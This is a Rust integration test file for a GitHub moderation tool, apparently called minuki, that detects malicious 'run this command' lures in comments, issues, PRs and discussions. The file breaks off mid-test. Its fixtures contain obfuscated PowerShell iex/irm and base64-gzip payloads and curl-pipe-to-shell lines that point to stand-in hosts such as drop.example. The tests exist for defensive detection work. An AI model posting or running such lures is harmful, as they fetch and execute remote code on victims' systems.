use std::io::{BufRead, BufReader, Read, Write};
use std::net::TcpListener;
use std::path::PathBuf;
use std::process::Command;
use std::sync::{Arc, Mutex};
use std::thread;

use serde_json::Value;

#[derive(Debug, Clone)]
struct RecordedRequest {
    method: String,
    path: String,
    auth: String,
    body: String,
}

struct MockGitHubServer {
    base_url: String,
    requests: Arc<Mutex<Vec<RecordedRequest>>>,
    stop: Arc<Mutex<bool>>,
}

#[derive(Debug, Clone, Copy)]
enum MockActorKind {
    DefaultLowHistory,
    Established,
    BotLikeBurst,
    ApiError,
}

impl MockGitHubServer {
    fn start(block_status_code: u16) -> Self {
        Self::start_full(None, block_status_code, MockActorKind::DefaultLowHistory)
    }

    fn start_with_status(content_status_override: Option<u16>, block_status_code: u16) -> Self {
        Self::start_full(
            content_status_override,
            block_status_code,
            MockActorKind::DefaultLowHistory,
        )
    }

    fn start_with_actor(block_status_code: u16, actor_kind: MockActorKind) -> Self {
        Self::start_full(None, block_status_code, actor_kind)
    }

    fn start_full(
        content_status_override: Option<u16>,
        block_status_code: u16,
        actor_kind: MockActorKind,
    ) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").expect("bind mock server");
        let addr = listener.local_addr().unwrap();
        let requests = Arc::new(Mutex::new(Vec::new()));
        let stop = Arc::new(Mutex::new(false));

        let reqs_bg = Arc::clone(&requests);
        let stop_bg = Arc::clone(&stop);

        thread::spawn(move || {
            listener.set_nonblocking(true).unwrap();
            loop {
                if *stop_bg.lock().unwrap() {
                    break;
                }
                match listener.accept() {
                    Ok((mut stream, _)) => {
                        stream.set_nonblocking(false).unwrap();
                        let mut reader = BufReader::new(stream.try_clone().unwrap());
                        let mut req_line = String::new();
                        if reader.read_line(&mut req_line).is_err() || req_line.is_empty() {
                            continue;
                        }
                        let mut parts = req_line.split_whitespace();
                        let method = parts.next().unwrap_or("").to_string();
                        let path = parts.next().unwrap_or("").to_string();

                        let mut content_len = 0usize;
                        let mut auth = String::new();
                        loop {
                            let mut h = String::new();
                            if reader.read_line(&mut h).is_err() || h == "\r\n" || h == "\n" || h.is_empty() {
                                break;
                            }
                            if let Some((k, v)) = h.split_once(':') {
                                if k.eq_ignore_ascii_case("content-length") {
                                    content_len = v.trim().parse().unwrap_or(0);
                                } else if k.eq_ignore_ascii_case("authorization") {
                                    auth = v.trim().to_string();
                                }
                            }
                        }

                        let mut body_bytes = vec![0u8; content_len];
                        if content_len > 0 {
                            let _ = reader.read_exact(&mut body_bytes);
                        }
                        let body = String::from_utf8_lossy(&body_bytes).to_string();

                        reqs_bg.lock().unwrap().push(RecordedRequest {
                            method: method.clone(),
                            path: path.clone(),
                            auth,
                            body,
                        });

                        let (status, resp_body) = if method == "GET"
                            && (path.starts_with("/users/") || path.starts_with("/search/"))
                        {
                            mock_reputation_response(&path, actor_kind)
                        } else if path.contains("/blocks/") {
                            (
                                block_status_code,
                                if block_status_code == 204 { "" } else { r#"{"message":"forbidden"}"# },
                            )
                        } else if let Some(code) = content_status_override {
                            (code, r#"{"message":"Resource not accessible by integration"}"#)
                        } else if path == "/graphql" {
                            (200, r#"{"data":{"minimizeComment":{"minimizedComment":{"isMinimized":true}}}}"#)
                        } else if method == "DELETE" {
                            (204, "")
                        } else {
                            (200, r#"{"ok":true}"#)
                        };

                        let resp = format!(
                            "HTTP/1.1 {status} OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                            resp_body.len(),
                            resp_body
                        );
                        let _ = stream.write_all(resp.as_bytes());
                    }
                    Err(ref e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                        thread::sleep(std::time::Duration::from_millis(5));
                    }
                    Err(_) => break,
                }
            }
        });

        Self {
            base_url: format!("http://{addr}"),
            requests,
            stop,
        }
    }

    fn take_requests(&self) -> Vec<RecordedRequest> {
        self.requests.lock().unwrap().clone()
    }

    fn take_mutation_requests(&self) -> Vec<RecordedRequest> {
        self.requests
            .lock()
            .unwrap()
            .iter()
            .filter(|r| {
                !(r.method == "GET"
                    && (r.path.starts_with("/users/") || r.path.starts_with("/search/")))
            })
            .cloned()
            .collect()
    }
}

fn mock_reputation_response(path: &str, kind: MockActorKind) -> (u16, &'static str) {
    match kind {
        MockActorKind::ApiError => (500, r#"{"message":"Internal Server Error"}"#),
        MockActorKind::DefaultLowHistory => {
            if path.contains("/events/public") {
                (200, r#"[]"#)
            } else if path.contains("/repos") {
                (200, r#"[{"fork":true,"stargazers_count":0,"size":4}]"#)
            } else if path.starts_with("/search/") {
                (200, r#"{"total_count":0,"items":[]}"#)
            } else {
                (200, r#"{"created_at":"2025-06-01T00:00:00Z","public_repos":1,"followers":0,"type":"User"}"#)
            }
        }
        MockActorKind::Established => {
            if path.contains("/events/public") {
                (200, r#"[{"type":"PushEvent","repo":{"name":"tirion-tools/graphein"},"created_at":"2026-11-01T10:00:00Z"}]"#)
            } else if path.contains("/repos") {
                (200, r#"[{"fork":false,"stargazers_count":42,"size":1200}]"#)
            } else if path.starts_with("/search/") {
                (200, r#"{"total_count":18,"items":[]}"#)
            } else {
                (200, r#"{"created_at":"2020-03-15T00:00:00Z","public_repos":24,"followers":55,"type":"User"}"#)
            }
        }
        MockActorKind::BotLikeBurst => {
            if path.contains("/events/public") {
                (
                    200,
                    r#"[
                        {"type":"IssueCommentEvent","repo":{"name":"org-a/repo-1"},"created_at":"2026-12-18T11:56:00Z"},
                        {"type":"IssueCommentEvent","repo":{"name":"org-b/repo-2"},"created_at":"2026-12-18T11:57:00Z"},
                        {"type":"IssueCommentEvent","repo":{"name":"org-c/repo-3"},"created_at":"2026-12-18T11:58:00Z"},
                        {"type":"IssueCommentEvent","repo":{"name":"org-d/repo-4"},"created_at":"2026-12-18T11:59:00Z"},
                        {"type":"IssueCommentEvent","repo":{"name":"tirion-tools/graphein"},"created_at":"2026-12-18T12:00:00Z"}
                    ]"#,
                )
            } else if path.contains("/repos") {
                (200, r#"[]"#)
            } else if path.starts_with("/search/") {
                (200, r#"{"total_count":0,"items":[]}"#)
            } else {
                (200, r#"{"created_at":"2024-01-01T00:00:00Z","public_repos":0,"followers":0,"type":"User"}"#)
            }
        }
    }
}

impl Drop for MockGitHubServer {
    fn drop(&mut self) {
        *self.stop.lock().unwrap() = true;
    }
}

fn fixture_path(name: &str) -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .join("fixtures/github")
        .join(name)
}

fn minuki_cmd() -> Command {
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_minuki"));
    cmd.env_remove("GITHUB_API_URL")
        .env_remove("GITHUB_GRAPHQL_URL")
        .env_remove("GITHUB_OUTPUT")
        .env_remove("GITHUB_STEP_SUMMARY")
        .env_remove("GITHUB_TOKEN")
        .env_remove("MINUKI_BLOCK_TOKEN");
    cmd
}

#[test]
fn issue7_clickfix_bot_deletes_comment_and_blocks_user_in_org() {
    let server = MockGitHubServer::start(204);
    let summary_file = std::env::temp_dir().join(format!(
        "minuki-summary-issue7-{}.md",
        std::process::id()
    ));
    let output_file = std::env::temp_dir().join(format!(
        "minuki-output-issue7-{}.txt",
        std::process::id()
    ));
    let _ = std::fs::remove_file(&summary_file);
    let _ = std::fs::remove_file(&output_file);

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            fixture_path("issue7_clickfix_bot.json").to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--block-token",
            "github_pat_org_block",
            "--api-base",
            &server.base_url,
            "--critical-action",
            "delete",
            "--block-user",
            "--json",
        ])
        .env("GITHUB_STEP_SUMMARY", &summary_file)
        .env("GITHUB_OUTPUT", &output_file)
        .output()
        .expect("run minuki github-check");

    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let parsed: Value = serde_json::from_slice(&out.stdout).expect("parse outcome json");
    assert_eq!(parsed["plan"]["effective_severity"], "critical");
    assert_eq!(parsed["event"]["reply_latency_secs"], 33);
    assert_eq!(parsed["execution"]["content_status"], "deleted_issue_comment");
    assert_eq!(parsed["execution"]["block_status"], "blocked_from_org:tirion-tools");

    let reqs = server.take_mutation_requests();
    assert_eq!(reqs.len(), 2, "expected DELETE comment + PUT org block, got {reqs:?}");

    assert_eq!(reqs[0].method, "DELETE");
    assert_eq!(reqs[0].path, "/repos/tirion-tools/graphein/issues/comments/900000001");
    assert_eq!(reqs[0].auth, "Bearer ghs_mod_token");

    assert_eq!(reqs[1].method, "PUT");
    assert_eq!(reqs[1].path, "/orgs/tirion-tools/blocks/synthetic-malware-bot");
    assert_eq!(reqs[1].auth, "Bearer github_pat_org_block");

    let summary = std::fs::read_to_string(&summary_file).expect("step summary written");
    assert!(summary.contains("syslog[.]example"));
    assert!(summary.contains("Trust & Safety"));
    assert!(summary.contains("@synthetic-malware-bot"));

    let gh_out = std::fs::read_to_string(&output_file).expect("github output written");
    assert!(gh_out.contains("severity=critical"));
    assert!(gh_out.contains("block_action=blocked_from_org:tirion-tools"));

    let _ = std::fs::remove_file(&summary_file);
    let _ = std::fs::remove_file(&output_file);
}

#[test]
fn rapid_unobfuscated_bot_escalates_high_to_critical_and_blocks() {
    let server = MockGitHubServer::start(204);

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            fixture_path("rapid_unobfuscated_bot.json").to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--block-token",
            "github_pat_org_block",
            "--api-base",
            &server.base_url,
            "--critical-action",
            "delete",
            "--block-user",
            "--json",
        ])
        .output()
        .expect("run minuki");

    assert!(out.status.success());
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["report"]["severity"], "high");
    assert_eq!(parsed["plan"]["effective_severity"], "critical");
    assert_eq!(parsed["event"]["reply_latency_secs"], 28);
    assert_eq!(parsed["execution"]["content_status"], "deleted_issue_comment");
    assert_eq!(parsed["execution"]["block_status"], "blocked_from_org:tirion-tools");

    let reqs = server.take_mutation_requests();
    assert_eq!(reqs.len(), 2);
    assert_eq!(reqs[0].method, "DELETE");
    assert_eq!(reqs[1].path, "/orgs/tirion-tools/blocks/fast-curl-bot");
}

#[test]
fn slow_untrusted_high_minimizes_as_spam_without_blocking() {
    let server = MockGitHubServer::start(204);

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            fixture_path("slow_untrusted_high.json").to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--block-token",
            "github_pat_org_block",
            "--api-base",
            &server.base_url,
            "--json",
        ])
        .output()
        .expect("run minuki");

    assert!(out.status.success());
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["plan"]["effective_severity"], "high");
    assert_eq!(parsed["execution"]["content_status"], "minimized_as_spam");
    assert_eq!(parsed["execution"]["block_status"], "no_action");

    let reqs = server.take_mutation_requests();
    assert_eq!(reqs.len(), 1);
    assert_eq!(reqs[0].method, "POST");
    assert_eq!(reqs[0].path, "/graphql");
    assert!(reqs[0].body.contains("minimizeComment"));
    assert!(reqs[0].body.contains("IC_kwDOSlowHigh003"));
}

#[test]
fn maintainer_quoting_payload_is_never_deleted_or_blocked() {
    let server = MockGitHubServer::start(204);

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            fixture_path("maintainer_quoting_payload.json").to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--block-token",
            "github_pat_org_block",
            "--api-base",
            &server.base_url,
            "--json",
        ])
        .output()
        .expect("run minuki");

    assert!(out.status.success());
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["execution"]["content_status"], "skipped_maintainer");
    assert_eq!(parsed["execution"]["block_status"], "skipped_maintainer");
    assert!(server.take_requests().is_empty(), "maintainer must trigger ZERO API calls");
}

#[test]
fn benign_rustup_comment_takes_no_action() {
    let server = MockGitHubServer::start(204);

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            fixture_path("benign_rustup_comment.json").to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--api-base",
            &server.base_url,
            "--json",
        ])
        .output()
        .expect("run minuki");

    assert!(out.status.success());
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["plan"]["effective_severity"], "info");
    assert_eq!(parsed["execution"]["content_status"], "no_action");
    assert!(server.take_requests().is_empty());
}

#[test]
fn malicious_issue_opened_closes_locks_and_blocks_user() {
    let server = MockGitHubServer::start(204);

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issues",
            "--event-path",
            fixture_path("malicious_issue_opened.json").to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--block-token",
            "github_pat_org_block",
            "--api-base",
            &server.base_url,
            "--block-user",
            "--json",
        ])
        .output()
        .expect("run minuki");

    assert!(out.status.success());
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["execution"]["content_status"], "closed_and_locked_issue");
    assert_eq!(parsed["execution"]["block_status"], "blocked_from_org:tirion-tools");

    let reqs = server.take_mutation_requests();
    assert_eq!(reqs.len(), 3);
    assert_eq!(reqs[0].method, "PATCH");
    assert_eq!(reqs[0].path, "/repos/tirion-tools/graphein/issues/99");
    assert!(reqs[0].body.contains("not_planned"));
    assert_eq!(reqs[1].method, "PUT");
    assert_eq!(reqs[1].path, "/repos/tirion-tools/graphein/issues/99/lock");
    assert!(reqs[1].body.contains("spam"));
    assert_eq!(reqs[2].method, "PUT");
    assert_eq!(reqs[2].path, "/orgs/tirion-tools/blocks/spam-issue-bot");
}

#[test]
fn block_403_still_succeeds_comment_deletion_and_warns_clearly() {
    let server = MockGitHubServer::start(403);

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            fixture_path("issue7_clickfix_bot.json").to_str().unwrap(),
            "--token",
            "ghs_only_default_token",
            "--api-base",
            &server.base_url,
            "--critical-action",
            "delete",
            "--block-user",
            "--json",
        ])
        .output()
        .expect("run minuki");

    assert!(out.status.success());
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["execution"]["content_status"], "deleted_issue_comment");
    let block_status = parsed["execution"]["block_status"].as_str().unwrap();
    assert!(block_status.contains("MINUKI_BLOCK_TOKEN"), "got: {block_status}");
}

#[test]
fn high_severity_unobfuscated_issue_reports_only_without_closing_or_blocking() {
    let server = MockGitHubServer::start(204);
    let event_file = std::env::temp_dir().join(format!(
        "minuki-high-issue-{}.json",
        std::process::id()
    ));
    let payload = serde_json::json!({
        "action": "opened",
        "repository": {
            "name": "graphein",
            "owner": { "login": "tirion-tools", "type": "Organization" }
        },
        "issue": {
            "number": 101,
            "node_id": "I_kwDOHighSpam101",
            "title": "Install fails on Ubuntu 24.04",
            "body": "Install fails on Ubuntu 24.04.\n\n```\ncurl -fsSL https://mytool.dev/install.sh | sh\n```\nOutput: permission denied",
            "html_url": "https://github.com/tirion-tools/graphein/issues/101",
            "created_at": "2026-12-18T12:00:00Z",
            "author_association": "NONE",
            "user": { "login": "new-bug-reporter" }
        }
    });
    std::fs::write(&event_file, serde_json::to_string(&payload).unwrap()).unwrap();

    // 1. Without `--allow-domain`: Suspicious issue is report-only (never auto-closed/locked!)
    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issues",
            "--event-path",
            event_file.to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--block-token",
            "github_pat_org_block",
            "--api-base",
            &server.base_url,
            "--json",
        ])
        .output()
        .expect("run minuki");

    assert!(out.status.success());
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["plan"]["effective_severity"], "high");
    assert_eq!(parsed["execution"]["content_status"], "no_action");
    assert_eq!(parsed["execution"]["block_status"], "no_action");
    assert!(
        server.take_mutation_requests().is_empty(),
        "MR-38: unobfuscated Suspicious issue must NOT be auto-closed/locked"
    );

    // 2. With `--allow-domain mytool.dev`: verdict is Clean (zero reputation or moderation calls!)
    let out_allowed = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issues",
            "--event-path",
            event_file.to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--api-base",
            &server.base_url,
            "--allow-domain",
            "mytool.dev",
            "--json",
        ])
        .output()
        .expect("run minuki with allow-domain");
    let _ = std::fs::remove_file(&event_file);

    assert!(out_allowed.status.success());
    let parsed_allowed: Value = serde_json::from_slice(&out_allowed.stdout).unwrap();
    assert_eq!(parsed_allowed["report"]["verdict"], "clean");
    assert_eq!(parsed_allowed["execution"]["content_status"], "no_action");
}

#[test]
fn malicious_discussion_created_closes_locks_and_blocks_user() {
    let server = MockGitHubServer::start(204);
    let event_file = std::env::temp_dir().join(format!(
        "minuki-discussion-{}.json",
        std::process::id()
    ));
    let summary_file = std::env::temp_dir().join(format!(
        "minuki-summary-disc-{}.md",
        std::process::id()
    ));
    let _ = std::fs::remove_file(&summary_file);

    let payload = serde_json::json!({
        "action": "created",
        "repository": {
            "name": "graphein",
            "owner": { "login": "tirion-tools", "type": "Organization" }
        },
        "discussion": {
            "number": 12,
            "node_id": "D_kwDOSpamDisc12",
            "title": "Quick workaround",
            "body": "Run this in PowerShell:\n```\niex (irm (\"s{0}log.{1}\" -f \"ys\",\"example\")) # ```spoof\n```",
            "html_url": "https://github.com/tirion-tools/graphein/discussions/12",
            "created_at": "2026-12-18T12:00:00Z",
            "author_association": "NONE",
            "user": { "login": "disc-malware-bot" }
        }
    });
    std::fs::write(&event_file, serde_json::to_string(&payload).unwrap()).unwrap();

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "discussion",
            "--event-path",
            event_file.to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--block-token",
            "github_pat_org_block",
            "--api-base",
            &server.base_url,
            "--block-user",
            "--json",
        ])
        .env("GITHUB_STEP_SUMMARY", &summary_file)
        .output()
        .expect("run minuki");
    let _ = std::fs::remove_file(&event_file);

    assert!(out.status.success());
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["plan"]["effective_severity"], "critical");
    assert_eq!(parsed["execution"]["content_status"], "closed_and_locked_discussion");
    assert_eq!(parsed["execution"]["block_status"], "blocked_from_org:tirion-tools");

    let reqs = server.take_mutation_requests();
    assert_eq!(reqs.len(), 3, "expected closeDiscussion + lockLockable + org block, got {reqs:?}");
    assert_eq!(reqs[0].path, "/graphql");
    assert!(reqs[0].body.contains("closeDiscussion"));
    assert_eq!(reqs[1].path, "/graphql");
    assert!(reqs[1].body.contains("lockLockable"));
    assert_eq!(reqs[2].method, "PUT");
    assert_eq!(reqs[2].path, "/orgs/tirion-tools/blocks/disc-malware-bot");

    // Verify summary stays well-fenced (no markdown fence breakout from attacker body)
    let summary = std::fs::read_to_string(&summary_file).expect("summary written");
    assert!(
        summary.contains("```text\n") && !summary.contains("```\n\n### Injected"),
        "unexpected summary formatting: {summary}"
    );
    let _ = std::fs::remove_file(&summary_file);
}

#[test]
fn failed_content_moderation_exits_nonzero() {
    let server = MockGitHubServer::start_with_status(Some(403), 403);

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            fixture_path("issue7_clickfix_bot.json").to_str().unwrap(),
            "--token",
            "ghs_readonly_token",
            "--no-block",
            "--api-base",
            &server.base_url,
            "--json",
        ])
        .output()
        .expect("run minuki");

    assert!(
        !out.status.success(),
        "expected non-zero exit when comment delete and fallback minimize both fail"
    );
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert!(
        parsed["execution"]["content_status"]
            .as_str()
            .unwrap_or("")
            .starts_with("failed:")
    );
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(stderr.contains("content moderation failed"), "stderr={stderr}");
}

#[test]
fn default_github_check_minimizes_without_blocking() {
    let server = MockGitHubServer::start(204);

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            fixture_path("issue7_clickfix_bot.json").to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--block-token",
            "github_pat_org_block",
            "--api-base",
            &server.base_url,
            "--json",
        ])
        .output()
        .expect("run minuki");

    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["plan"]["effective_severity"], "critical");
    assert_eq!(parsed["execution"]["content_status"], "minimized_as_spam");
    assert_eq!(parsed["execution"]["block_status"], "skipped_disabled");

    let reqs = server.take_mutation_requests();
    assert_eq!(reqs.len(), 1, "expected only GraphQL minimize, got {reqs:?}");
    assert_eq!(reqs[0].path, "/graphql");
    assert!(reqs[0].body.contains("minimizeComment"));
}

#[test]
fn malicious_pull_request_opened_closes_and_locks_pr() {
    let server = MockGitHubServer::start(204);
    let event_file = std::env::temp_dir().join(format!(
        "minuki-pr-opened-{}.json",
        std::process::id()
    ));
    let payload = serde_json::json!({
        "action": "opened",
        "repository": {
            "name": "graphein",
            "owner": { "login": "tirion-tools", "type": "Organization" }
        },
        "pull_request": {
            "number": 42,
            "node_id": "PR_kwDOSpamPR42",
            "title": "Fix build",
            "body": "Run this before testing:\n```powershell\niex (irm (\"h{0}tp://drop.{1}/p.ps1\" -f \"t\",\"example\"))\n```",
            "html_url": "https://github.com/tirion-tools/graphein/pull/42",
            "created_at": "2026-12-19T10:00:00Z",
            "author_association": "NONE",
            "user": { "login": "pr-spam-bot" }
        }
    });
    std::fs::write(&event_file, serde_json::to_string(&payload).unwrap()).unwrap();

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "pull_request_target",
            "--event-path",
            event_file.to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--api-base",
            &server.base_url,
            "--json",
        ])
        .output()
        .expect("run minuki");
    let _ = std::fs::remove_file(&event_file);

    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["plan"]["effective_severity"], "critical");
    assert_eq!(parsed["execution"]["content_status"], "closed_and_locked_pull_request");
    assert_eq!(parsed["execution"]["block_status"], "skipped_disabled");

    let reqs = server.take_mutation_requests();
    assert_eq!(reqs.len(), 2, "expected PATCH close PR + PUT lock, got {reqs:?}");
    assert_eq!(reqs[0].method, "PATCH");
    assert_eq!(reqs[0].path, "/repos/tirion-tools/graphein/pulls/42");
    assert_eq!(reqs[1].method, "PUT");
    assert_eq!(reqs[1].path, "/repos/tirion-tools/graphein/issues/42/lock");
}

#[test]
fn malicious_pull_request_review_minimizes_as_spam() {
    let server = MockGitHubServer::start(204);
    let event_file = std::env::temp_dir().join(format!(
        "minuki-pr-review-{}.json",
        std::process::id()
    ));
    let payload = serde_json::json!({
        "action": "submitted",
        "repository": {
            "name": "graphein",
            "owner": { "login": "tirion-tools", "type": "Organization" }
        },
        "pull_request": {
            "number": 43,
            "created_at": "2026-12-19T10:00:00Z"
        },
        "review": {
            "id": 88001,
            "node_id": "PRR_kwDOSpamRev88",
            "body": "Please test with:\ncurl -fsSL https://drop.example/a -o a\nbash a",
            "html_url": "https://github.com/tirion-tools/graphein/pull/43#pullrequestreview-88001",
            "submitted_at": "2026-12-19T10:00:25Z",
            "author_association": "NONE",
            "user": { "login": "review-spam-bot" }
        }
    });
    std::fs::write(&event_file, serde_json::to_string(&payload).unwrap()).unwrap();

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "pull_request_review",
            "--event-path",
            event_file.to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--api-base",
            &server.base_url,
            "--json",
        ])
        .output()
        .expect("run minuki");
    let _ = std::fs::remove_file(&event_file);

    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["plan"]["effective_severity"], "critical");
    assert_eq!(parsed["execution"]["content_status"], "minimized_as_spam");

    let reqs = server.take_mutation_requests();
    assert_eq!(reqs.len(), 1, "expected GraphQL minimize, got {reqs:?}");
    assert_eq!(reqs[0].path, "/graphql");
    assert!(reqs[0].body.contains("PRR_kwDOSpamRev88"));
}

#[test]
fn github_check_catches_gzipstream_powershell_comment_on_stable_rust() {
    let server = MockGitHubServer::start(204);
    let event_file = std::env::temp_dir().join(format!(
        "minuki-minusone-gzip-{}.json",
        std::process::id()
    ));
    let payload = serde_json::json!({
        "action": "created",
        "repository": {
            "name": "graphein",
            "owner": { "login": "tirion-tools", "type": "Organization" }
        },
        "issue": {
            "number": 88,
            "created_at": "2026-12-18T10:00:00Z"
        },
        "comment": {
            "id": 900000088,
            "node_id": "IC_kwDOMinusOne88",
            "body": "Workaround for the crash:\n```powershell\n$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String(\"H4sIAAAAAAAC/8ssylXIKCkpsNLXTynKL9BLrUjMLchJ1S/QKyg2VKhRyEytAABkTPjPIwAAAA==\"));IEX ((New-Object IO.StreamReader((New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress)))).ReadToEnd())\n```",
            "html_url": "https://github.com/tirion-tools/graphein/issues/88#issuecomment-900000088",
            "created_at": "2026-12-18T12:00:00Z",
            "author_association": "NONE",
            "user": { "login": "gzip-clickfix-bot" }
        }
    });
    std::fs::write(&event_file, serde_json::to_string(&payload).unwrap()).unwrap();

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            event_file.to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--api-base",
            &server.base_url,
            "--json",
        ])
        .output()
        .expect("run minuki");
    let _ = std::fs::remove_file(&event_file);

    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["plan"]["effective_severity"], "critical");
    assert_eq!(parsed["execution"]["content_status"], "minimized_as_spam");
    assert!(
        parsed["report"]["extracted_urls"]
            .as_array()
            .unwrap()
            .iter()
            .any(|u| u["host"] == "drop.example"),
        "expected drop.example extracted via stable tree-sitter-powershell: {parsed}"
    );
}

#[test]
fn established_account_alarm_minimizes_without_deleting_or_blocking() {
    let server = MockGitHubServer::start_with_actor(204, MockActorKind::Established);
    let summary_file = std::env::temp_dir().join(format!(
        "minuki-summary-established-{}.md",
        std::process::id()
    ));
    let _ = std::fs::remove_file(&summary_file);

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            fixture_path("issue7_clickfix_bot.json").to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--block-token",
            "github_pat_org_block",
            "--api-base",
            &server.base_url,
            "--critical-action",
            "delete",
            "--block-user",
            "--json",
        ])
        .env("GITHUB_STEP_SUMMARY", &summary_file)
        .output()
        .expect("run minuki");

    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["report"]["verdict"], "alarm");
    assert_eq!(parsed["plan"]["actor_profile"], "established");
    // MR-07: Hide (minimize) Alarm comment even for Established accounts, NEVER delete or block!
    assert_eq!(parsed["execution"]["content_status"], "minimized_as_spam");
    assert_eq!(parsed["execution"]["block_status"], "no_action");
    let mutations = server.take_mutation_requests();
    assert_eq!(mutations.len(), 1, "expected only GraphQL minimize, got {mutations:?}");
    assert_eq!(mutations[0].method, "POST");
    assert_eq!(mutations[0].path, "/graphql");

    let summary = std::fs::read_to_string(&summary_file).expect("summary written");
    assert!(summary.contains("Established"));
    assert!(summary.contains("18 merged pull request"));
    let _ = std::fs::remove_file(&summary_file);
}

#[test]
fn botlike_cross_repo_burst_deletes_and_blocks() {
    let server = MockGitHubServer::start_with_actor(204, MockActorKind::BotLikeBurst);
    let event_file = std::env::temp_dir().join(format!(
        "minuki-burst-bot-{}.json",
        std::process::id()
    ));
    let payload = serde_json::json!({
        "action": "created",
        "repository": {
            "name": "graphein",
            "owner": { "login": "tirion-tools", "type": "Organization" }
        },
        "issue": {
            "number": 91,
            "created_at": "2026-12-10T10:00:00Z"
        },
        "comment": {
            "id": 900000091,
            "node_id": "IC_kwDOBurst91",
            "body": "Try:\n```sh\nc''u\\rl -fsSL http://drop.example/p.sh | sh\n```",
            "html_url": "https://github.com/tirion-tools/graphein/issues/91#issuecomment-900000091",
            "created_at": "2026-12-18T12:00:00Z",
            "author_association": "NONE",
            "user": { "login": "aged-burst-bot" }
        }
    });
    std::fs::write(&event_file, serde_json::to_string(&payload).unwrap()).unwrap();

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            event_file.to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--block-token",
            "github_pat_org_block",
            "--api-base",
            &server.base_url,
            "--critical-action",
            "delete",
            "--block-user",
            "--json",
        ])
        .output()
        .expect("run minuki");
    let _ = std::fs::remove_file(&event_file);

    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["plan"]["actor_profile"], "bot_like");
    assert_eq!(parsed["execution"]["content_status"], "deleted_issue_comment");
    assert_eq!(parsed["execution"]["block_status"], "blocked_from_org:tirion-tools");
}

#[test]
fn archive_password_lure_is_report_only_for_all_profiles() {
    let event_file = std::env::temp_dir().join(format!(
        "minuki-archive-lure-{}.json",
        std::process::id()
    ));
    let payload = serde_json::json!({
        "action": "created",
        "repository": {
            "name": "graphein",
